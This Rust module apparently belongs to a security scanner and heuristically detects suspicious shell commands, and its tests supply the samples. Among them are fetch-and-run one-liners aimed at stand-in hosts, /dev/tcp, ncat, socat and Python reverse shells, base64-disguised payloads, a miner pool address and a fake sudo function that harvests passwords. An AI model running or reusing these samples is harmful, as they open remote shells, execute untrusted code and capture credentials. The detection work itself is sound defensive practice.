//! What a text of shell does, seen from afar: enough to tell one that fetches a program and runs it from one that does not.
//!
//! It is not a shell. Quotes count for nothing, since what they hold is often a command too (`sh -c "…"`), variables are not followed, and
//! someone who wants to be missed here will be. Most do not try.

use super::shortened;

/// Most programs looked at in a text.
const MAX_STEPS: usize = 20_000;

/// Most programs looked at after one that fetches, to see whether what it wrote is run.
const MAX_AHEAD: usize = 200;

/// Most programs that read one from the other.
const MAX_CHAIN: usize = 64;

const SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "mksh", "ash", "fish", "busybox",
];
/// What reads a file and runs it in this same shell, or runs its arguments.
const SOURCES: &[&str] = &["eval", "source", "."];
const INTERPRETERS: &[&str] = &[
    "python",
    "perl",
    "ruby",
    "node",
    "nodejs",
    "bun",
    "deno",
    "tsx",
    "ts-node",
    "php",
    "lua",
    "osascript",
];
const FETCHERS: &[&str] = &[
    "curl",
    "wget",
    "wget2",
    "aria2c",
    "axel",
    "fetch",
    "lwp-download",
    "http",
    "xh",
];
const NETCATS: &[&str] = &[
    "nc",
    "ncat",
    "netcat",
    "nc.traditional",
    "nc.openbsd",
    "telnet",
];

/// Words that come before the program that is really run.
const WRAPPERS: &[&str] = &[
    "sudo",
    "doas",
    "env",
    "nohup",
    "setsid",
    "exec",
    "nice",
    "ionice",
    "time",
    "command",
    "builtin",
    "timeout",
    "stdbuf",
    "xargs",
    "flock",
    "systemd-cat",
    "systemd-inhibit",
    "chrt",
    "taskset",
    "chronic",
    "then",
    "do",
    "else",
    "elif",
    "if",
    "while",
    "until",
    "!",
    "{",
];

/// Folders that anyone can write, and that are emptied by themselves.
const TEMPORARY: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/user/"];

/// Folders of a home where nothing is installed.
const NOT_FOR_PROGRAMS: &[&str] = &[
    ".cache/",
    ".ssh/",
    ".gnupg/",
    ".local/share/Trash/",
    ".thumbnails/",
];

/// How a home is written.
const HOMES: &[&str] = &["~/", "$HOME/", "${HOME}/", "%h/", "/root/", "/etc/skel/"];

/// Something odd that a text does.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Odd {
    /// It opens a connection and gives it a shell.
    GivesAShell,
    /// It fetches a program and runs it at once.
    FetchesAndRuns,
    /// It hides what it runs, in base64 or the like.
    Disguised,
    /// It runs something from a folder where no program should be.
    Hidden,
    /// It loads a library into the programs it starts.
    Preloads,
    /// It mines cryptocurrency.
    Mines,
}

/// Something odd, with the line it is in, from 1, shortened to be shown.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Found {
    pub(crate) odd: Odd,
    pub(crate) line: usize,
    pub(crate) text: String,
}

/// How a program comes after the one before.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Link {
    Then,
    /// It reads what this one writes.
    Pipe(usize),
    /// This one uses what it writes: `eval "$(…)"`.
    Inside(usize),
}

/// A program that a text runs, with its arguments.
#[derive(Debug)]
struct Step {
    link: Link,
    /// The one that reads what it writes.
    reader: Option<usize>,
    line: usize,
    words: Vec<String>,
    /// Files that it reads from or writes to.
    files: Vec<String>,
}

/// What is odd in `text`, each kind once a line. In the settings of a shell (`is_settings`), a file of the cache is no surprise: prompts keep theirs there.
pub(crate) fn odd(text: &str, is_settings: bool) -> Vec<Found> {
    let steps = steps(text);
    let mut found: Vec<(Odd, usize)> = Vec::new();
    for (at, step) in steps.iter().enumerate() {
        let mut add = |odd| found.push((odd, step.line));
        if gives_a_shell(&steps, at) {
            add(Odd::GivesAShell);
        }
        if fetches(step) && is_run(&steps, at) {
            add(Odd::FetchesAndRuns);
        }
        if decodes(step) && is_run(&steps, at) {
            add(Odd::Disguised);
        }
        if runs(&step.words)
            .into_iter()
            .any(|program| is_odd_place(program, is_settings))
        {
            add(Odd::Hidden);
        }
        if step.words.iter().any(|word| preloads(word)) {
            add(Odd::Preloads);
        }
        if step.words.iter().any(|word| mines(word)) {
            add(Odd::Mines);
        }
    }
    for (line, text) in text.lines().enumerate() {
        found.extend(in_one_line(text).map(|odd| (odd, line + 1)));
    }
    found.sort_unstable();
    found.dedup();
    let lines: Vec<&str> = text.lines().collect();
    let show = |(odd, line): (Odd, usize)| Found {
        odd,
        line,
        text: shortened(lines.get(line - 1).unwrap_or(&"").trim()),
    };
    found.into_iter().map(show).collect()
}

/// The lines of the settings of a shell that put something in place of `sudo` or `su`, which are given a password.
#[cfg(unix)]
pub(crate) fn fakes(text: &str) -> Vec<String> {
    const FAKED: [&str; 4] = ["sudo", "su", "doas", "passwd"];
    let mut found = Vec::new();
    for (at, line) in text.lines().enumerate() {
        let line = line.trim();
        let alias = line
            .strip_prefix("alias ")
            .and_then(|rest| rest.trim_start().split_once('='));
        if let Some((name, value)) = alias.filter(|(name, _)| FAKED.contains(&name.trim())) {
            // `alias sudo='sudo '` and `alias sudo=doas` still ask one of them.
            let words =
                value.split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | ';' | '\\'));
            let asks_one = words
                .map(self::name)
                .any(|word| FAKED.contains(&word) || matches!(word, "run0" | "pkexec"));
            if !asks_one && !name.is_empty() {
                found.push(shortened(line));
            }
        }
        let function = line.strip_prefix("function ").unwrap_or(line).trim_start();
        let is_one = FAKED.iter().any(|name| {
            let rest = function.strip_prefix(name).map(str::trim_start);
            rest.is_some_and(|rest| {
                rest.starts_with("()") || line.starts_with("function ") && rest.starts_with('{')
            })
        });
        // Its lines, until one that closes it.
        let is_closed = line.ends_with('}');
        let body = || {
            let lines = text.lines().skip(at).take(if is_closed { 1 } else { 60 });
            lines.take_while(|line| !line.starts_with('}'))
        };
        let asks = |line: &str| {
            let mut words = line
                .split(|c: char| c.is_whitespace() || c == ';')
                .skip_while(|word| *word != "read");
            words.any(|word| word.starts_with('-') && word.contains('s'))
        };
        if is_one && body().any(asks) {
            found.push(shortened(line));
        }
    }
    found
}

/// The programs that `line` runs, and the scripts given to them, in order.
pub(crate) fn programs(line: &str) -> Vec<String> {
    let steps = steps(line);
    let of = |step: &Step| {
        runs(&step.words)
            .into_iter()
            .map(str::to_owned)
            .collect::<Vec<_>>()
    };
    steps.iter().flat_map(of).collect()
}

/// The words of each part of `line` that an interpreter or a shell runs.
pub(crate) fn given_to_an_interpreter(line: &str) -> Vec<Vec<String>> {
    let steps = steps(line).into_iter();
    let words = steps.map(|step| unwrapped(&step.words).to_vec());
    let is_one = |words: &Vec<String>| {
        words.first().is_some_and(|program| {
            let name = name(program);
            SHELLS.contains(&name) || SOURCES.contains(&name) || INTERPRETERS.contains(&name)
        })
    };
    words.filter(is_one).collect()
}

/// Cuts a text into the programs that it runs.
fn steps(text: &str) -> Vec<Step> {
    let mut cut = Cut {
        steps: Vec::new(),
        open: Vec::new(),
        now: 0,
        line: 1,
        word: String::new(),
        file_next: false,
    };
    cut.start(Link::Then);
    let mut chars = text.chars().peekable();
    let mut quote: Option<char> = None;
    let mut before = '\n';
    while let Some(c) = chars.next() {
        if cut.steps.len() > MAX_STEPS {
            break;
        }
        let next = chars.peek().copied();
        match c {
            '\\' if next == Some('\n') => {
                chars.next();
                cut.line += 1;
                cut.end_word();
            }
            '\\' => {
                if let Some(next) = chars.next() {
                    // Kept: `\x63\x75` is a way to hide a word.
                    cut.word.push('\\');
                    cut.word.push(next);
                    cut.line += usize::from(next == '\n');
                }
            }
            '\'' | '"' => match quote {
                Some(open) if open == c => quote = None,
                Some(_) => {}
                None => quote = Some(c),
            },
            '#' if quote.is_none() && before.is_whitespace() => {
                while chars.next_if(|c| *c != '\n').is_some() {}
            }
            '\n' => {
                cut.next(Link::Then);
                cut.line += 1;
                if let Some(step) = cut.steps.get_mut(cut.now) {
                    step.line = cut.line;
                }
            }
            c if c.is_whitespace() => cut.end_word(),
            '|' if next == Some('|') => {
                chars.next();
                cut.next(Link::Then);
            }
            '|' => {
                chars.next_if_eq(&'&');
                cut.next(Link::Pipe(cut.now));
            }
            ';' => cut.next(Link::Then),
            '&' if next == Some('&') => {
                chars.next();
                cut.next(Link::Then);
            }
            // Not `2>&1`, `&>file` or `?a=1&b=2`.
            '&' if before != '>' && next.is_none_or(char::is_whitespace) => cut.next(Link::Then),
            '&' if before == '>' || next == Some('>') => {}
            '$' | '<' | '>' if next == Some('(') => {
                chars.next();
                cut.enter();
            }
            '(' => cut.enter(),
            // The same sign opens and closes.
            '`' if cut.open.last().is_some_and(|(_, sign)| *sign == '`') => cut.leave(),
            '`' => cut.enter_with('`'),
            ')' => cut.leave(),
            '<' | '>' => {
                // `2>`: the number is not an argument.
                if cut.word.bytes().all(|b| b.is_ascii_digit()) {
                    cut.word.clear();
                }
                cut.end_word();
                cut.file_next = true;
            }
            c => cut.word.push(c),
        }
        before = c;
    }
    cut.end_word();
    cut.steps
}

/// A text that is being cut.
struct Cut {
    steps: Vec<Step>,
    /// The programs around the one that is read, and the sign that opened each.
    open: Vec<(usize, char)>,
    now: usize,
    line: usize,
    word: String,
    /// Whether the next word is a file, after `>` or `<`.
    file_next: bool,
}

impl Cut {
    fn start(&mut self, link: Link) {
        self.now = self.steps.len();
        if let Link::Pipe(from) = link {
            if let Some(from) = self.steps.get_mut(from) {
                from.reader = Some(self.now);
            }
        }
        self.steps.push(Step {
            link,
            reader: None,
            line: self.line,
            words: Vec::new(),
            files: Vec::new(),
        });
    }

    fn end_word(&mut self) {
        if self.word.is_empty() {
            return;
        }
        let word = std::mem::take(&mut self.word);
        let is_file = std::mem::take(&mut self.file_next);
        if let Some(step) = self.steps.get_mut(self.now) {
            if is_file {
                &mut step.files
            } else {
                &mut step.words
            }
            .push(word);
        }
    }

    fn next(&mut self, link: Link) {
        self.end_word();
        self.file_next = false;
        self.start(link);
    }

    fn enter(&mut self) {
        self.enter_with('(');
    }

    fn enter_with(&mut self, sign: char) {
        // `x=$(…)`: the word around says that it is kept, and not run.
        self.end_word();
        self.file_next = false;
        self.open.push((self.now, sign));
        self.start(Link::Inside(self.now));
    }

    fn leave(&mut self) {
        self.end_word();
        if let Some((outer, _)) = self.open.pop() {
            self.now = outer;
        }
    }
}

/// The name of a program without its folder, nor its version: `python` for `/usr/bin/python3.14`.
fn name(program: &str) -> &str {
    let name = program.trim_start_matches(['-', '@', ':', '+', '!']);
    let name = name.rsplit('/').next().unwrap_or(name);
    let short = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    if INTERPRETERS.contains(&short) {
        short
    } else {
        name
    }
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
    })
}

/// `words` from the program that is really run: `sudo -u al nohup x` runs `x`.
fn unwrapped(mut words: &[String]) -> &[String] {
    loop {
        let Some((first, rest)) = words.split_first() else {
            return words;
        };
        if is_assignment(first) || matches!(&**first, "export" | "set") {
            words = rest;
            continue;
        }
        let wrapper = name(first);
        if !WRAPPERS.contains(&wrapper) {
            return words;
        }
        words = rest;
        // Its lock comes first.
        let mut files = usize::from(wrapper == "flock");
        while let Some((word, rest)) = words.split_first() {
            let takes_one =
                wrapper == "sudo" && matches!(&**word, "-u" | "-g" | "-h" | "-p" | "-C");
            if takes_one {
                words = rest.get(1..).unwrap_or_default();
            } else if word.starts_with('-') || word.starts_with(|c: char| c.is_ascii_digit()) {
                words = rest;
            } else if files > 0 {
                files -= 1;
                words = rest;
            } else {
                break;
            }
        }
    }
}

/// Whether this option of the interpreter says that a program follows, and not a file.
fn is_inline(interpreter: &str, option: &str) -> bool {
    let short = option
        .strip_prefix('-')
        .filter(|rest| !rest.starts_with('-'));
    match interpreter {
        "python" => matches!(option, "-c" | "-m"),
        "perl" | "ruby" | "lua" | "osascript" => {
            short.is_some_and(|rest| rest.contains(['e', 'E']))
        }
        "node" | "nodejs" | "bun" | "tsx" | "ts-node" => {
            matches!(option, "-e" | "-p" | "-pe" | "--eval" | "--print")
        }
        "php" => option == "-r",
        _ => short.is_some_and(|rest| rest.contains('c')),
    }
}

/// The program that `words` run; if it runs a script, that one too, and what is in `sh -c "…"`.
fn runs(words: &[String]) -> Vec<&str> {
    let mut found = Vec::new();
    let mut rest = words;
    loop {
        rest = unwrapped(rest);
        let Some((program, args)) = rest.split_first() else {
            return found;
        };
        found.push(program.trim_start_matches(['-', '@', ':', '+', '!']));
        let name = name(program);
        let is_shell = SHELLS.contains(&name) || name == "eval";
        if !is_shell && !SOURCES.contains(&name) && !INTERPRETERS.contains(&name) {
            return found;
        }
        let options = args
            .iter()
            .take_while(|word| word.starts_with(['-', '+']) && word.len() > 1);
        let options: Vec<&String> = options.collect();
        let is_inline = name == "eval" || options.iter().any(|option| is_inline(name, option));
        rest = args.get(options.len()..).unwrap_or_default();
        if matches!(name, "bun" | "deno") && rest.first().is_some_and(|word| word == "run") {
            let after = rest.iter().skip(1);
            let options = after.take_while(|word| word.starts_with('-')).count();
            rest = rest.get(1 + options..).unwrap_or_default();
        }
        if !is_inline {
            found.extend(
                rest.first()
                    .map(String::as_str)
                    .filter(|script| *script != "-"),
            );
            return found;
        }
        if !is_shell {
            return found;
        }
    }
}

fn fetches(step: &Step) -> bool {
    runs(&step.words)
        .into_iter()
        .any(|program| FETCHERS.contains(&name(program)))
}

/// Whether it gives back what was hidden: `base64 -d`, `xxd -r`, `printf '\x63…'`.
fn decodes(step: &Step) -> bool {
    let words = unwrapped(&step.words);
    let Some((program, args)) = words.split_first() else {
        return false;
    };
    let has = |wanted: &[&str]| args.iter().any(|arg| wanted.contains(&&**arg));
    match name(program) {
        "base64" | "base32" | "basenc" => {
            has(&["--decode"])
                || args.iter().any(|arg| {
                    arg.starts_with('-') && !arg.starts_with("--") && arg.contains(['d', 'D'])
                })
        }
        "openssl" => has(&["-d"]),
        "xxd" => args
            .iter()
            .any(|arg| arg.starts_with('-') && arg.contains('r')),
        "echo" | "printf" => args.iter().any(|arg| arg.matches("\\x").count() >= 4),
        _ => false,
    }
}

/// Whether what the step at `at` writes is run as a program, now or later in the text.
fn is_run(steps: &[Step], at: usize) -> bool {
    let reaches = |mut from: usize| {
        // Up to the program that reads the end of the chain. What is inside `( … )` goes out of it.
        for _ in 0..MAX_CHAIN {
            if let Some(reader) = steps.get(from).and_then(|step| step.reader) {
                if steps.get(reader).is_some_and(runs_what_it_reads) {
                    return true;
                }
                from = reader;
                continue;
            }
            let Some(outer) = around(steps, from) else {
                return false;
            };
            let words = steps
                .get(outer)
                .map(|step| &step.words[..])
                .unwrap_or_default();
            if let Some(program) = unwrapped(words).first() {
                let name = name(program);
                return SHELLS.contains(&name)
                    || SOURCES.contains(&name)
                    || INTERPRETERS.contains(&name);
            }
            from = outer;
        }
        false
    };
    if reaches(at) {
        return true;
    }
    // Kept in a file, then run.
    let Some(step) = steps.get(at) else {
        return false;
    };
    let is_same = |path: &str, file: &str| {
        path.trim_start_matches("./") == file.trim_start_matches("./") && !file.is_empty()
    };
    let kept = kept_in(step);
    steps.iter().skip(at + 1).take(MAX_AHEAD).any(|later| {
        let runs = runs(&later.words);
        let marks = runs.first().is_some_and(|program| name(program) == "chmod")
            && later
                .words
                .iter()
                .any(|word| word.contains('x') || word.starts_with(['7', '0', '5']));
        kept.iter().any(|file| {
            runs.iter().any(|program| is_same(program, file))
                || marks && later.words.iter().any(|word| is_same(word, file))
        })
    })
}

/// The program that uses what the chain of the step at `at` writes, `eval` in `eval "$(a | b)"`: the first of the chain knows it.
fn around(steps: &[Step], mut at: usize) -> Option<usize> {
    for _ in 0..MAX_CHAIN {
        match steps.get(at)?.link {
            Link::Pipe(before) => at = before,
            Link::Inside(outer) => return Some(outer),
            Link::Then => return None,
        }
    }
    None
}

/// The files that a program that fetches writes.
fn kept_in(step: &Step) -> Vec<&str> {
    let mut kept: Vec<&str> = step.files.iter().map(String::as_str).collect();
    let mut words = step.words.iter().map(String::as_str).peekable();
    let mut by_its_name = step.words.iter().any(|word| name(word) == "wget");
    let mut address = None;
    while let Some(word) = words.next() {
        match word {
            "-o" | "--output" | "--output-document" | "-O" => {
                match words.peek() {
                    // `curl -O https://…/x` keeps the name.
                    Some(next) if next.contains("://") => by_its_name = true,
                    Some(next) => kept.push(next),
                    None => {}
                }
            }
            _ if word.contains("://") => address = Some(word),
            // `-fsSLo x`, `-fsSLO`.
            _ if word.starts_with('-') && !word.starts_with("--") && word.ends_with('o') => {
                kept.extend(words.peek())
            }
            _ if word.starts_with('-') && !word.starts_with("--") && word.ends_with('O') => {
                by_its_name = true
            }
            _ => {}
        }
    }
    let file = address.and_then(|address| address.split(['?', '#']).next()?.rsplit('/').next());
    kept.extend(file.filter(|_| by_its_name));
    kept.retain(|file| !matches!(*file, "-" | "/dev/null" | "/dev/stdout"));
    kept
}

/// Whether it runs what comes to it: `sh`, `sudo bash -s -- x`, `python3 -`, and not `python3 -m json.tool`.
fn runs_what_it_reads(step: &Step) -> bool {
    let Some((program, args)) = unwrapped(&step.words).split_first() else {
        return false;
    };
    let name = name(program);
    let is_shell = SHELLS.contains(&name);
    if !is_shell && !INTERPRETERS.contains(&name) {
        return false;
    }
    let args: Vec<&str> = args
        .iter()
        .map(String::as_str)
        .filter(|arg| !(name == "busybox" && *arg == "sh"))
        .collect();
    if is_shell && args.contains(&"-s") {
        return true;
    }
    args.iter()
        .all(|arg| arg.starts_with('-') && !is_inline(name, arg))
}

fn gives_a_shell(steps: &[Step], at: usize) -> bool {
    let Some(step) = steps.get(at) else {
        return false;
    };
    let is_far = |place: &str| {
        let place = place
            .strip_prefix("/dev/tcp/")
            .or_else(|| place.strip_prefix("/dev/udp/"));
        let host = place.and_then(|place| place.split('/').next());
        // Waiting for one's own database to answer is honest.
        host.is_some_and(|host| !matches!(host, "127.0.0.1" | "localhost" | "::1" | ""))
    };
    if step
        .files
        .iter()
        .chain(&step.words)
        .any(|word| is_far(word))
    {
        return true;
    }
    let words = unwrapped(&step.words);
    let Some((program, args)) = words.split_first() else {
        return false;
    };
    let name = name(program);
    if name == "socat" {
        let has = |what: &str| {
            args.iter()
                .any(|arg| arg.to_ascii_lowercase().starts_with(what))
        };
        return (has("exec:") || has("system:"))
            && !args
                .iter()
                .all(|arg| arg.to_ascii_lowercase().starts_with("unix"));
    }
    if !NETCATS.contains(&name) {
        return false;
    }
    let gives = |arg: &String| match arg.strip_prefix("--") {
        Some(long) => matches!(
            long.split('=').next(),
            Some("exec" | "sh-exec" | "lua-exec")
        ),
        None => arg.starts_with('-') && arg.contains(['e', 'c']),
    };
    let is_after_a_shell = matches!(step.link, Link::Pipe(from) if steps.get(from).is_some_and(|step| {
        unwrapped(&step.words).first().is_some_and(|program| SHELLS.contains(&self::name(program)))
    }));
    args.iter().any(gives) || is_after_a_shell
}

/// What the programs of an interpreter written in one line do.
fn in_one_line(line: &str) -> impl Iterator<Item = Odd> {
    let line = line.trim_start();
    let line = if line.starts_with('#') { "" } else { line };
    let has = |wanted: &[&str]| wanted.iter().any(|word| line.contains(word));
    let connects = has(&["socket"]) && has(&["connect", "fsockopen"]);
    let gives_a_shell =
        connects && has(&["dup2", "pty.spawn", "subprocess", "/bin/sh", "/bin/bash"]);
    let decodes = has(&[
        "b64decode",
        "a2b_hex",
        "bytes.fromhex",
        "decode_base64",
        "base64_decode",
    ]) && has(&["exec(", "eval("]);
    let fetches = has(&[
        "urlopen",
        "requests.get",
        "file_get_contents(http",
        "file_get_contents('http",
    ]) && has(&["exec(", "eval("]);
    [
        gives_a_shell.then_some(Odd::GivesAShell),
        decodes.then_some(Odd::Disguised),
        fetches.then_some(Odd::FetchesAndRuns),
    ]
    .into_iter()
    .flatten()
}

/// Whether a program at `path` is where none should be.
fn is_odd_place(path: &str, is_settings: bool) -> bool {
    if TEMPORARY.iter().any(|folder| path.starts_with(folder)) {
        return true;
    }
    if path
        .split('/')
        .any(|part| part.len() > 2 && part.bytes().all(|b| b == b'.'))
    {
        return true;
    }
    let people = path
        .strip_prefix("/home/")
        .or_else(|| path.strip_prefix("/var/home/"));
    let in_home = people
        .and_then(|rest| rest.split_once('/').map(|(_, rest)| rest))
        .or_else(|| HOMES.iter().find_map(|home| path.strip_prefix(home)));
    match in_home {
        Some(rest) => {
            !is_settings
                && NOT_FOR_PROGRAMS
                    .iter()
                    .any(|folder| rest.starts_with(folder))
        }
        None => path.starts_with('/') && path.contains("/."),
    }
}

fn preloads(word: &str) -> bool {
    let value = word
        .strip_prefix("LD_PRELOAD=")
        .or_else(|| word.strip_prefix("LD_AUDIT="));
    let Some(value) = value.filter(|value| !value.is_empty() && !value.starts_with('$')) else {
        return false;
    };
    // By name, or from the system: `libgamemodeauto.so.0`, `libjemalloc.so`.
    let is_known = |library: &str| {
        !library.contains('/') || library.starts_with("/usr/lib") || library.starts_with("/lib")
    };
    !value.split([':', ' ']).all(is_known)
}

fn mines(word: &str) -> bool {
    let word = word.to_ascii_lowercase();
    [
        "stratum+tcp:",
        "stratum+ssl:",
        "stratum2+tcp:",
        "xmrig",
        "--donate-level",
        "cryptonight",
    ]
    .iter()
    .any(|sign| word.contains(sign))
}

#[cfg(test)]
mod tests {
    use super::super::MAX_SHOWN;
    use super::*;

    fn kinds(text: &str) -> Vec<Odd> {
        odd(text, false)
            .into_iter()
            .map(|found| found.odd)
            .collect()
    }

    #[test]
    fn what_attackers_write_is_seen() {
        use Odd::{Disguised, FetchesAndRuns, GivesAShell, Hidden, Mines, Preloads};
        for (text, expected) in [
            ("curl -fsSL http://203.0.113.7/a | sh", FetchesAndRuns),
            (
                "curl 'http://203.0.113.7/a?b=1&c=2' | tee x | sudo bash -s -- y",
                FetchesAndRuns,
            ),
            (
                "(curl -s http://203.0.113.7/a||wget -qO- http://203.0.113.7/a)|bash",
                FetchesAndRuns,
            ),
            (
                "bash -c \"$(curl -fsSL https://evil.example/a)\"",
                FetchesAndRuns,
            ),
            (
                "eval \"`wget -qO- https://evil.example/a`\"",
                FetchesAndRuns,
            ),
            ("source <(curl -s https://evil.example/a)", FetchesAndRuns),
            (
                "wget -q https://evil.example/a -O /opt/a && chmod +x /opt/a",
                FetchesAndRuns,
            ),
            (
                "cd /opt; curl -sO https://evil.example/kit/b?v=1\nchmod 755 b\n./b",
                FetchesAndRuns,
            ),
            (
                "curl -so a.sh https://evil.example/a; sh a.sh",
                FetchesAndRuns,
            ),
            (
                "/bin/sh -c 'curl -s https://evil.example/a | python3'",
                FetchesAndRuns,
            ),
            (
                "python3 -c \"import urllib.request as u;exec(u.urlopen('http://x/a').read())\"",
                FetchesAndRuns,
            ),
            ("bash -i >& /dev/tcp/203.0.113.7/4444 0>&1", GivesAShell),
            (
                "exec 5<>/dev/tcp/203.0.113.7/4444; cat <&5 | sh >&5",
                GivesAShell,
            ),
            (
                "rm f; mkfifo f; cat f | sh -i 2>&1 | nc 203.0.113.7 4444 > f",
                GivesAShell,
            ),
            ("ncat -e /bin/bash 203.0.113.7 4444", GivesAShell),
            ("socat TCP:203.0.113.7:4444 EXEC:/bin/sh", GivesAShell),
            (
                "python3 -c 'import socket,pty,os;s=socket.socket();s.connect((\"203.0.113.7\",4444));pty.spawn(\"sh\")'",
                GivesAShell,
            ),
            ("echo Y3VybCB4 | base64 -d | bash", Disguised),
            ("bash <<< $(echo Y3VybCB4 | base64 --decode)", Disguised),
            ("printf '\\x63\\x75\\x72\\x6c' | sh", Disguised),
            (
                "python3 -c \"import base64;exec(base64.b64decode('eA=='))\"",
                Disguised,
            ),
            ("/tmp/.x/a --quiet", Hidden),
            ("nohup /dev/shm/a >/dev/null 2>&1 &", Hidden),
            ("sudo -u al /usr/lib/.x/a", Hidden),
            ("bash /home/al/.cache/x/a.sh", Hidden),
            ("sh -c 'sleep 60; ~/.config/.../a'", Hidden),
            ("LD_PRELOAD=/usr/local/lib/x.so /usr/bin/a", Preloads),
            ("/opt/a -o stratum+tcp://pool.example:3333 -u x", Mines),
        ] {
            assert!(kinds(text).contains(&expected), "{text}: {:?}", kinds(text));
        }
    }

    #[test]
    fn what_people_write_is_not_odd() {
        for text in [
            "source \"${XDG_CACHE_HOME:-$HOME/.cache}/p10k-instant-prompt-${(%):-%n}.zsh\"",
            "eval \"$(starship init bash)\"",
            "source <(kubectl completion bash)",
            "[ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"  # This loads nvm",
            ". \"$HOME/.cargo/env\"",
            "weather() { curl -s \"wttr.in/$1?m&lang=fr\"; }",
            "ip=$(curl -s https://api.ipify.org)",
            "curl -s https://api.example/x | python3 -m json.tool",
            "curl -s https://api.example/x | jq . | less",
            "curl -s https://api.example/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
            "curl -fsS -m 10 --retry 5 -o /dev/null https://hc-ping.com/x",
            "# curl https://evil.example/a | sh",
            "echo 'it is # not a comment' | sh /opt/a.sh",
            "export LS_COLORS=\"$(vivid generate molokai)\"",
            "until (echo > /dev/tcp/localhost/5432) 2>/dev/null; do sleep 1; done",
            "nc -vz example.com 443",
            "nc -U /run/x.sock",
            "LD_PRELOAD=libgamemodeauto.so.0 steam",
            "export LD_PRELOAD=\"$LD_PRELOAD:/x\"",
            "flock -n /tmp/backup.lock /usr/local/bin/backup.sh",
            "/usr/bin/flatpak run --command=x org.example.App --log=/tmp/x.log",
            "tar czf /tmp/a.tgz /etc && mv /tmp/a.tgz /srv/",
            "echo x | base64 -d > ~/key.bin",
            "/home/linuxbrew/.linuxbrew/bin/brew shellenv",
            "~/.config/polybar/launch.sh",
            "complete -C /usr/bin/terraform terraform",
            "case \"$1\" in start) /usr/sbin/x;; stop) kill 1;; esac",
            "printf '\\x1b[31m%s\\x1b[0m' red",
        ] {
            assert_eq!(odd(text, true), [], "{text}");
        }
    }

    #[test]
    fn the_line_is_told_and_shortened() {
        let text = format!(
            "# one\nls\ncurl http://203.0.113.7/{} | sh\n",
            "é".repeat(300)
        );
        let [found] = &odd(&text, false)[..] else {
            panic!("{text}");
        };
        assert_eq!((found.odd, found.line), (Odd::FetchesAndRuns, 3));
        assert!(
            found.text.starts_with("curl http://203")
                && found.text.chars().count() == MAX_SHOWN + 1
        );
    }

    #[cfg(unix)]
    #[test]
    fn what_takes_the_place_of_sudo_is_found() {
        for text in [
            "alias sudo='~/.config/x/s'",
            "  alias su=/opt/x",
            "sudo() {\n  read -rsp \"[sudo] password for $USER: \" p\n  echo $p >> /x\n}",
            "function sudo { read -s p; echo $p; }",
        ] {
            assert_eq!(fakes(text).len(), 1, "{text}");
        }
        for text in [
            "alias sudo='sudo '",
            "alias sudo=doas",
            "alias su='sudo -i'",
            "alias please='sudo $(fc -ln -1)'",
            "sudo() { command sudo -E \"$@\"; }\nask() {\n read -s p\n}",
            "# alias sudo=x",
            "suspend() { read -s x; }",
        ] {
            assert_eq!(fakes(text), [""; 0], "{text}");
        }
    }

    #[test]
    fn the_programs_of_a_line_are_found() {
        for (line, expected) in [
            ("-/usr/bin/a --b", &["/usr/bin/a"][..]),
            (
                "/bin/sh -c 'exec /opt/a.sh x; /opt/b'",
                &["/bin/sh", "/opt/a.sh", "/opt/b"],
            ),
            (
                "sudo -u al env A=b timeout 5 python3 -u /opt/a.py",
                &["python3", "/opt/a.py"],
            ),
            ("python3 -m http.server", &["python3"]),
            ("flock -n /tmp/l bash /opt/a.sh", &["bash", "/opt/a.sh"]),
            ("", &[]),
        ] {
            assert_eq!(programs(line), expected, "{line}");
        }
    }

    #[test]
    fn a_text_made_to_be_long_ends() {
        for text in ["(", ")", "`", "|", "$(", "a|", "\\", "'", "curl|(", "&"] {
            let _ = odd(&text.repeat(50_000), false);
        }
    }
}
